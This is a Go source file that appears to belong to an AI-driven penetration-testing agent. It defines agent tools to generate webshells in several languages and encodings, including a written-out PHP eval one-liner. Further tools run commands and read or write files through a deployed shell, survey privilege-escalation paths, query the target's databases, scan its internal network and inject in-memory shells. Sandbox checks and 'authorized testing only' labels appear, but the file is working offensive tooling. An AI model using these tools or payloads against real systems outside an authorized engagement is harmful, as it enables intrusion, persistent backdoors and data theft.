package agent

// tools_webshell.go — webshell generation and connection tools (ported from the AI-PENTEST webshell module).
// webshell_gen: generate a server-side shell file for a language x encoder combination (AntSword raw / Behinder aes / Godzilla xor / one-liner form-cmd).
// webshell_exec: send encrypted requests to a deployed shell to execute commands / file operations, parsing responses by the __WS_*__ protocol markers.

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/Autumn-27/artex/webshell"
	actool "github.com/Autumn-27/norma/tool"
)

// wsWorkDir is where generated webshell files are written. It follows the
// run's workspace (droidDir = the intent's run dir, set by worker.execute) and
// falls back to workBase, then the system temp directory when neither is wired
// (tests / standalone).
func (t *ToolSet) wsWorkDir() string {
	if t.droidDir != "" {
		return filepath.Join(t.droidDir, "webshells")
	}
	if t.workBase != "" {
		return filepath.Join(t.workBase, "webshells")
	}
	return filepath.Join(os.TempDir(), "forang-webshells")
}

func (t *ToolSet) webshellGen() actool.CoreTool {
	return writeTool("webshell_gen",
		"Generate a webshell server-side file. Combinations: languages php/jsp/jspx/py/node support raw (AntSword) / aes (Behinder 3.0) / xor (Godzilla); asp/aspx support raw only. The form-cmd encoder generates no file (use it with a one-liner `<?php eval($_POST['cmd']); ?>`). The file is written under webshells/ in the task working directory, and the full code is returned for delivery.",
		obj(map[string]any{
			"script_type": str("Script language: php / jsp / jspx / asp / aspx / py / node"),
			"encoder":     str("Encoder: raw / aes / xor (asp/aspx support raw only)"),
			"password":    str("Connection password (aes/xor derive the key from its md5)"),
			"filename":    str("Optional: output filename, defaults to shell.<extension>"),
			"carrier":     str("Optional: ''/script = a plain script shell (default); java = Java dynamic payload carrier (jsp/jspx only, the target only needs JRE8+, no script engine required)"),
		}, "script_type", "encoder", "password"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				ScriptType string `json:"script_type"`
				Encoder    string `json:"encoder"`
				Password   string `json:"password"`
				Filename   string `json:"filename"`
				Carrier    string `json:"carrier"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("failed to parse parameters: " + err.Error()), nil
			}
			if strings.TrimSpace(a.Password) == "" {
				return actool.Errorf("password is required"), nil
			}
			genCarrier := a.Carrier
			if genCarrier == "java" {
				genCarrier = "java"
			}
			var code string
			var err error
			if genCarrier == "java" {
				code, err = webshell.GenerateJavaCarrier(a.ScriptType, a.Encoder, a.Password)
			} else {
				code, err = webshell.GenerateShell(a.ScriptType, a.Encoder, a.Password)
			}
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			name := a.Filename
			if strings.TrimSpace(name) == "" {
				name = "shell." + webshell.FileExt(a.ScriptType)
			}
			name = filepath.Base(name) // guard against path traversal
			dir := t.wsWorkDir()
			if err := os.MkdirAll(dir, 0o700); err != nil {
				return actool.Errorf("failed to create the output directory: " + err.Error()), nil
			}
			p := filepath.Join(dir, name)
			if err := os.WriteFile(p, []byte(code), 0o600); err != nil {
				return actool.Errorf("failed to write the file: " + err.Error()), nil
			}
			t.recordAction("webshell_gen", fmt.Sprintf("generated %s/%s webshell (%d bytes)", a.ScriptType, a.Encoder, len(code)), map[string]any{
				"script_type": a.ScriptType, "encoder": a.Encoder, "filename": name, "result": "ok",
			})
			return actool.Text(fmt.Sprintf("✅ webshell generated: %s (%s/%s, %d bytes)\nConnection parameters: url=<deployment URL> password=%q encoder=%s script_type=%s\nAfter deploying, verify with webshell_exec (start with op=test).\n---- file content ----\n%s",
				p, a.ScriptType, a.Encoder, len(code), a.Password, a.Encoder, a.ScriptType, code)), nil
		})
}

func (t *ToolSet) webshellExec() actool.CoreTool {
	return writeTool("webshell_exec",
		"Connect to a deployed webshell and run an operation. op: exec (default, run a command)/test (connectivity check)/list (list a directory)/read (read a file)/write (write a file). Requests are encrypted according to encoder (raw=AntSword/aes=Behinder/xor=Godzilla/form-cmd=one-liner), and responses are parsed by the __WS_*__ markers into output and cwd. For authorized testing only.",
		obj(map[string]any{
			"url":         str("Full webshell URL"),
			"password":    str("Connection password (with form-cmd you can use 'field:xxx' to set the field name, default cmd)"),
			"encoder":     str("Encoder: raw / aes / xor / form-cmd, default raw"),
			"script_type": str("Script language: php / jsp / jspx / asp / aspx / py / node, default php"),
			"op":          str("Operation: test / exec / list / read / write, default exec"),
			"cmd":         str("The command when op=exec"),
			"path":        str("Target path for op=list/read/write"),
			"content":     str("Text content for op=write (use content_b64 for binary)"),
			"content_b64": str("base64 data when op=write writes binary"),
			"cwd":         str("Optional: working directory for exec (chdir on the shell side)"),
			"carrier":     str("Optional: ''/script = a plain script shell (default); java = Java dynamic payload carrier (jsp/jspx only, supports test/exec/info only)"),
			"disguise":    str("Optional: response-body disguise chain png/pdf/gif; empty = raw ciphertext (the target-side carrier must support the chain)"),
			"timeout":     intp("Optional: HTTP timeout in seconds, default 30"),
		}, "url", "password"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if SandboxContextMissing(ctx) {
				return actool.Errorf("webshell_exec needs a task sandbox in ARTEX_SANDBOX=required mode, but this conversation has no sandbox context (no local fallback). Run it as a task."), nil
			}
			var a struct {
				URL        string `json:"url"`
				Password   string `json:"password"`
				Encoder    string `json:"encoder"`
				ScriptType string `json:"script_type"`
				Op         string `json:"op"`
				Cmd        string `json:"cmd"`
				Path       string `json:"path"`
				Content    string `json:"content"`
				ContentB64 string `json:"content_b64"`
				Cwd        string `json:"cwd"`
				Carrier    string `json:"carrier"`
				Disguise   string `json:"disguise"`
				Timeout    int    `json:"timeout"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("failed to parse parameters: " + err.Error()), nil
			}
			if strings.TrimSpace(a.URL) == "" || strings.TrimSpace(a.Password) == "" {
				return actool.Errorf("url and password are required"), nil
			}
			if a.Encoder == "" {
				a.Encoder = "raw"
			}
			if a.ScriptType == "" {
				a.ScriptType = "php"
			}
			if a.Op == "" {
				a.Op = "exec"
			}
			cli := t.wsClientFrom(ctx, wsConn{
				URL: a.URL, Password: a.Password, Encoder: a.Encoder, ScriptType: a.ScriptType,
				Cwd: a.Cwd, Carrier: a.Carrier, Disguise: a.Disguise, Timeout: a.Timeout,
			})
			if a.Timeout <= 0 {
				cli.Timeout = 30 * time.Second
			}
			params := webshell.P{Cmd: a.Cmd, Cwd: a.Cwd, Path: a.Path, Content: a.Content, B64Data: a.ContentB64}
			res, err := cli.RoundTrip(a.Op, params)
			if err != nil {
				t.recordAction("webshell_exec", "webshell call failed ("+a.Op+")", map[string]any{
					"target": a.URL, "op": a.Op, "cmd": truncateStr(a.Cmd, 200), "result": "fail", "error": truncateStr(err.Error(), 200),
				})
				return actool.Errorf("webshell call failed: " + err.Error()), nil
			}
			var b strings.Builder
			if !res.OK {
				fmt.Fprintf(&b, "❌ op=%s failed: %s", a.Op, res.Error)
				t.recordAction("webshell_exec", "webshell "+a.Op+" failed", map[string]any{
					"target": a.URL, "op": a.Op, "cmd": truncateStr(a.Cmd, 200), "result": "fail", "error": truncateStr(res.Error, 200),
				})
				return actool.Text(b.String()), nil
			}
			// Record the action in the graph: every successful shell operation becomes an action node in the exploration graph.
			actionSum := "Webshell " + a.Op
			switch a.Op {
			case "test":
				actionSum = "webshell liveness check (PONG)"
			case "exec":
				actionSum = "webshell command execution: " + truncateStr(strings.Join(strings.Fields(a.Cmd), " "), 80)
			case "list":
				actionSum = "webshell directory listing: " + truncateStr(a.Path, 80)
			case "read":
				actionSum = "webshell file read: " + truncateStr(a.Path, 80)
			case "write":
				actionSum = "webshell file write: " + truncateStr(a.Path, 80)
			}
			t.recordAction("webshell_exec", actionSum, map[string]any{
				"target": a.URL, "op": a.Op, "cmd": truncateStr(a.Cmd, 200),
				"result": "ok", "encoder": a.Encoder,
			})
			switch a.Op {
			case "test":
				fmt.Fprintf(&b, "✅ shell alive (PONG nonce=%s)", res.Output)
			case "exec":
				out := res.Output
				if len(out) > 8000 {
					out = out[:8000] + "\n...(truncated, " + fmt.Sprint(len(res.Output)) + " chars in total)"
				}
				b.WriteString("✅ command output:\n" + out)
				if res.CWD != "" {
					b.WriteString("\n[cwd] " + res.CWD)
				}
			case "list":
				b.WriteString("✅ directory listing (JSON, fields name/size/is_dir/mtime):\n" + strings.TrimSpace(res.Output))
			case "read":
				saved := ""
				if a.Path != "" {
					local := filepath.Join(t.wsWorkDir(), "download_"+filepath.Base(strings.ReplaceAll(a.Path, "\\", "/")))
					if err := os.MkdirAll(t.wsWorkDir(), 0o700); err == nil {
						if err := os.WriteFile(local, res.Data, 0o600); err == nil {
							saved = "(saved locally: " + local + ")"
						}
					}
				}
				preview := res.Data
				if len(preview) > 2000 {
					preview = preview[:2000]
				}
				if isTexty(preview) {
					fmt.Fprintf(&b, "✅ read %d bytes%s:\n%s", len(res.Data), saved, string(preview))
				} else {
					fmt.Fprintf(&b, "✅ read %d bytes (binary)%s", len(res.Data), saved)
				}
			case "write":
				b.WriteString("✅ write succeeded: " + a.Path)
			default:
				b.WriteString("✅ done: " + strings.TrimSpace(res.Output))
			}
			return actool.Text(b.String()), nil
		})
}

// wsClientFrom builds a connection from tool input (exec/plugin/privesc share the same field semantics as gen).
// In ARTEX_SANDBOX=required mode the client sends every request from inside
// the task sandbox through its egress proxy (SandboxSender) instead of from
// the panel host, which has no route to the target there.
func (t *ToolSet) wsClientFrom(ctx context.Context, c wsConn) *webshell.Client {
	timeout := time.Duration(c.Timeout) * time.Second
	if timeout <= 0 {
		timeout = 30 * time.Second
	}
	cli := &webshell.Client{
		URL: c.URL, Password: c.Password, Encoder: c.Encoder, ScriptType: c.ScriptType,
		Cwd: c.Cwd, Timeout: timeout,
		Carrier: c.Carrier, Disguise: c.Disguise,
		Proxy: t.egressProxyFor(c.URL), // test-network egress: internal targets go out via socks5/http
	}
	if SandboxRequired() {
		cli.Ctx = ctx
		cli.SandboxSender = WebshellSandboxSender()
	}
	return cli
}

// wsConn holds the connection fields shared by the tools.
type wsConn struct {
	URL        string `json:"url"`
	Password   string `json:"password"`
	Encoder    string `json:"encoder"`
	ScriptType string `json:"script_type"`
	Cwd        string `json:"cwd"`
	Carrier    string `json:"carrier"`
	Disguise   string `json:"disguise"`
	Timeout    int    `json:"timeout"`
}

func (c *wsConn) normalize() {
	if c.Encoder == "" {
		c.Encoder = "raw"
	}
	if c.ScriptType == "" {
		c.ScriptType = "php"
	}
}

// webshellPrivesc analyzes privilege-escalation surface: collects the target's escalation surface read-only and outputs structured conclusions.
//
// Deliberately ships no Potato / exploit binaries: an unclear authorization state would taint AGPL distribution, and in practice they get flagged by AV anyway.
// The platform decides "which path is viable"; the actual exploitation is the agent's next decision.
func (t *ToolSet) webshellPrivesc() actool.CoreTool {
	return writeTool("webshell_privesc",
		"Analyze the privilege-escalation surface of a webshell target (entirely read-only, never changing target state): identify the OS and running account, SUID/sudo configuration, writable sensitive paths, scheduled tasks, docker.sock, kernel version, Windows token privileges and service paths, etc., and return a risk-ranked conclusion. No exploits are bundled; you decide how to exploit based on the conclusion. Works with php/jsp script carriers and Java dynamic payloads.",
		obj(map[string]any{
			"url":         str("Full webshell URL"),
			"password":    str("Connection password"),
			"encoder":     str("Encoder: raw / aes / xor / form-cmd, default raw"),
			"script_type": str("Script language: php / jsp / jspx / asp / aspx / py / node, default php"),
			"carrier":     str("Carrier: ''/script for a plain script shell; java for a Java dynamic payload"),
			"disguise":    str("Optional: response-body disguise chain png/pdf/gif"),
			"timeout":     intp("Optional: per-command timeout in seconds, default 30"),
		}, "url", "password"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if SandboxContextMissing(ctx) {
				return actool.Errorf("webshell_privesc needs a task sandbox in ARTEX_SANDBOX=required mode, but this conversation has no sandbox context (no local fallback). Run it as a task."), nil
			}
			var a wsConn
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("failed to parse parameters: " + err.Error()), nil
			}
			if strings.TrimSpace(a.URL) == "" || strings.TrimSpace(a.Password) == "" {
				return actool.Errorf("url and password are required"), nil
			}
			a.normalize()
			rep, err := webshell.RunPrivesc(t.wsClientFrom(ctx, a))
			if err != nil {
				t.recordAction("webshell_privesc", "privilege-escalation surface analysis failed", map[string]any{
					"target": a.URL, "result": "fail", "error": truncateStr(err.Error(), 200),
				})
				return actool.Errorf("privilege-escalation surface analysis failed: " + err.Error()), nil
			}
			crit := 0
			for _, f := range rep.Findings {
				if f.Risk == "critical" || f.Risk == "high" {
					crit++
				}
			}
			t.recordAction("webshell_privesc", fmt.Sprintf("privilege-escalation surface analysis (%s, %d leads / %d high risk)", rep.OS, len(rep.Findings), crit), map[string]any{
				"target": a.URL, "os": rep.OS, "user": rep.User, "findings": len(rep.Findings), "high": crit, "result": "ok",
			})
			return actool.Text(fmt.Sprintf("✅ privilege-escalation surface analysis complete: %s %s (%d leads, of which %d are high/critical)\nNote: everything below is a read-only collection result; nothing was exploited.\n\n%s",
				rep.OS, rep.Host, len(rep.Findings), crit, rep.Text)), nil
		})
}

// webshellPlugin is the plugin channel: databases / internal network scanning / processes / in-memory shells.
//
// Division of labor with webshell_exec: exec goes through command execution (limited by which commands exist on the target),
// while this goes through the "run code inside the target process" plugin channel — list connections without netstat,
// connect to a database without a mysql client, and mount an in-memory shell into the container without writing any file.
func (t *ToolSet) webshellPlugin() actool.CoreTool {
	return writeTool("webshell_plugin",
		"Run a plugin on a deployed webshell (equivalent to the console plugin panel). op values: db_exec (connect directly to its internal database as the target and run SQL)/db_probe (probe which JDBC drivers are available on the target classpath)/net_scan (scan internal network ports using the target as a pivot)/net_list (list the target's local TCP connections without relying on netstat)/proc_list (process list; reads /proc on Linux, uses tasklist on Windows)/servlet_list (enumerate Servlet/Filter registrations and mappings to see the filter chain and exposed management endpoints)/jar_load (dynamically load a jar already on the target and probe drivers)/screenshot (capture the screen; headless servers will honestly report it as unavailable)/zip (archive a file or directory on the target, recursing into directories)/unzip (extract; out-of-bounds entries are dropped)/memshell_add_filter (inject an in-memory shell)/memshell_list (list injected in-memory shells)/memshell_del (uninstall an in-memory shell; injection only has dedicated paths for Tomcat/Jetty — containers such as Undertow have been observed rejecting runtime Filter registration (UT010041) and will report the error honestly, so don't retry in a loop). Also available with carrier=java (the payload is rewritten on JDK-native APIs): if the target classpath has no driver for db, point jar_path at a driver jar on the target (comma-separated for several; driver bundles often depend on slf4j) and the payload bypasses DriverManager to call driver.connect directly. For authorized testing only.",
		obj(map[string]any{
			"url":         str("Full webshell URL"),
			"password":    str("Connection password"),
			"encoder":     str("Encoder: raw / aes / xor / form-cmd, default raw"),
			"script_type": str("Script language: php / jsp / jspx / asp / aspx / py / node, default php"),
			"carrier":     str("Carrier: ''/script for a plain script shell; java for a Java dynamic payload"),
			"disguise":    str("Optional: response-body disguise chain png/pdf/gif"),
			"op":          str("Plugin operation: db_exec / db_probe / net_scan / net_list / proc_list / servlet_list / jar_load / screenshot / zip / unzip / memshell_*"),
			"db_type":     str("Database type for op=db_exec: mysql / pgsql / sqlite / sqlserver / oracle"),
			"host":        str("Database host for op=db_exec (relative to the target machine)"),
			"port":        str("Database port for op=db_exec"),
			"user":        str("Username for op=db_exec"),
			"pass":        str("Password for op=db_exec"),
			"db":          str("Database name for op=db_exec (a file path for sqlite)"),
			"sql":         str("SQL for op=db_exec"),
			"scan_host":   str("Target host/IP for op=net_scan (internal network)"),
			"scan_ports":  str("Ports for op=net_scan, comma-separated, a-b ranges supported"),
			"filter_name": str("Filter name for op=memshell_*"),
			"gate_header": str("Gate request header name for op=memshell_add_filter"),
			"gate_value":  str("Gate request header value for op=memshell_add_filter"),
			"filter":      str("Filter term for op=proc_list (a plain number matches the PID exactly, otherwise fuzzy match on command line/process name)"),
			"jar_path":    str("For op=db_exec/jar_load: jar path on the target (comma-separated for several); db_exec uses it to load JDBC drivers outside the classpath"),
			"src_path":    str("Source path for op=zip/unzip: for zip the file or directory to archive, for unzip the archive path"),
			"dst_path":    str("Destination path for op=zip/unzip: for zip the resulting .zip path, for unzip the extraction directory"),
			"timeout":     intp("Optional: HTTP timeout in seconds, default 60 (databases/scans can be slow)"),
		}, "url", "password", "op"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if SandboxContextMissing(ctx) {
				return actool.Errorf("webshell_plugin needs a task sandbox in ARTEX_SANDBOX=required mode, but this conversation has no sandbox context (no local fallback). Run it as a task."), nil
			}
			var a struct {
				wsConn
				Op         string `json:"op"`
				DBType     string `json:"db_type"`
				Host       string `json:"host"`
				Port       string `json:"port"`
				User       string `json:"user"`
				Pass       string `json:"pass"`
				DB         string `json:"db"`
				SQL        string `json:"sql"`
				ScanHost   string `json:"scan_host"`
				ScanPorts  string `json:"scan_ports"`
				FilterName string `json:"filter_name"`
				GateHeader string `json:"gate_header"`
				GateValue  string `json:"gate_value"`
				Filter     string `json:"filter"`
				JarPath    string `json:"jar_path"`
				SrcPath    string `json:"src_path"`
				DstPath    string `json:"dst_path"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("failed to parse parameters: " + err.Error()), nil
			}
			if strings.TrimSpace(a.URL) == "" || strings.TrimSpace(a.Password) == "" {
				return actool.Errorf("url and password are required"), nil
			}
			if strings.TrimSpace(a.Op) == "" {
				return actool.Errorf("op is required (db_exec/net_scan/net_list/proc_list/memshell_*)"), nil
			}
			a.normalize()
			// The Java carrier only understands bytecode: reject plugins with no equivalent implementation locally instead of wasting a network round trip
			if a.Carrier == "java" && !webshell.JavaExtSupported(a.Op) {
				return actool.Errorf(fmt.Sprintf("the Java carrier does not support %q: available are db_exec/db_probe/net_scan/net_list/proc_list/servlet_list/jar_load/screenshot/zip/unzip/memshell_*", a.Op)), nil
			}
			// Upfront parameter validation: these errors usually surface on the target side as a bare "execution failed", giving no clue what went wrong
			switch a.Op {
			case "zip", "unzip":
				if strings.TrimSpace(a.SrcPath) == "" || strings.TrimSpace(a.DstPath) == "" {
					return actool.Errorf("op=" + a.Op + " requires src_path and dst_path"), nil
				}
			case "db_exec":
				if strings.TrimSpace(a.SQL) == "" {
					return actool.Errorf("op=db_exec requires sql"), nil
				}
			case "net_scan":
				if strings.TrimSpace(a.ScanHost) == "" || strings.TrimSpace(a.ScanPorts) == "" {
					return actool.Errorf("op=net_scan requires scan_host and scan_ports"), nil
				}
			case "memshell_add_filter":
				if strings.TrimSpace(a.FilterName) == "" {
					a.FilterName = "forangFilter"
				}
				if strings.TrimSpace(a.GateHeader) == "" || a.GateValue == "" {
					return actool.Errorf("op=memshell_add_filter requires gate_header and gate_value (without a gate you are effectively leaving a backdoor open on the target)"), nil
				}
			}
			cli := t.wsClientFrom(ctx, a.wsConn)
			if cli.Timeout <= 30*time.Second {
				cli.Timeout = 60 * time.Second // plugins are slower than exec: database connections and port scans take time
			}
			p := webshell.ExtParams{
				DBType: a.DBType, Host: a.Host, Port: a.Port, User: a.User, Pass: a.Pass,
				DB: a.DB, SQL: a.SQL, ScanHost: a.ScanHost, ScanPorts: a.ScanPorts,
				FilterName: a.FilterName, GateHeader: a.GateHeader, GateValue: a.GateValue,
				Cmd: a.Filter, JarPath: a.JarPath, SrcPath: a.SrcPath, DstPath: a.DstPath,
			}
			res, err := cli.RoundTripExt(a.Op, p)
			if err != nil {
				t.recordAction("webshell_plugin", "plugin failed ("+a.Op+")", map[string]any{
					"target": a.URL, "op": a.Op, "result": "fail", "error": truncateStr(err.Error(), 200),
				})
				return actool.Errorf("plugin execution failed: " + err.Error()), nil
			}
			if !res.OK {
				t.recordAction("webshell_plugin", "plugin returned failure ("+a.Op+")", map[string]any{
					"target": a.URL, "op": a.Op, "result": "fail", "error": truncateStr(res.Error, 200),
				})
				return actool.Text("❌ op=" + a.Op + " failed: " + res.Error), nil
			}
			out := strings.TrimSpace(res.Output)
			if len(out) > 12000 {
				out = out[:12000] + "\n...(truncated, " + fmt.Sprint(len(res.Output)) + " chars in total)"
			}
			t.recordAction("webshell_plugin", "webshell plugin: "+a.Op, map[string]any{
				"target": a.URL, "op": a.Op, "result": "ok",
				"host": a.ScanHost, "sql": truncateStr(a.SQL, 200), "ports": truncateStr(a.ScanPorts, 100),
			})
			return actool.Text("✅ op=" + a.Op + " complete:\n" + out), nil
		})
}

// isTexty roughly decides whether bytes are printable text (for the read preview).
func isTexty(b []byte) bool {
	n := 0
	for _, c := range b {
		if c == '\n' || c == '\r' || c == '\t' || (c >= 0x20 && c < 0x7f) || c >= 0x80 {
			n++
		}
	}
	return len(b) == 0 || n*10 >= len(b)*9
}
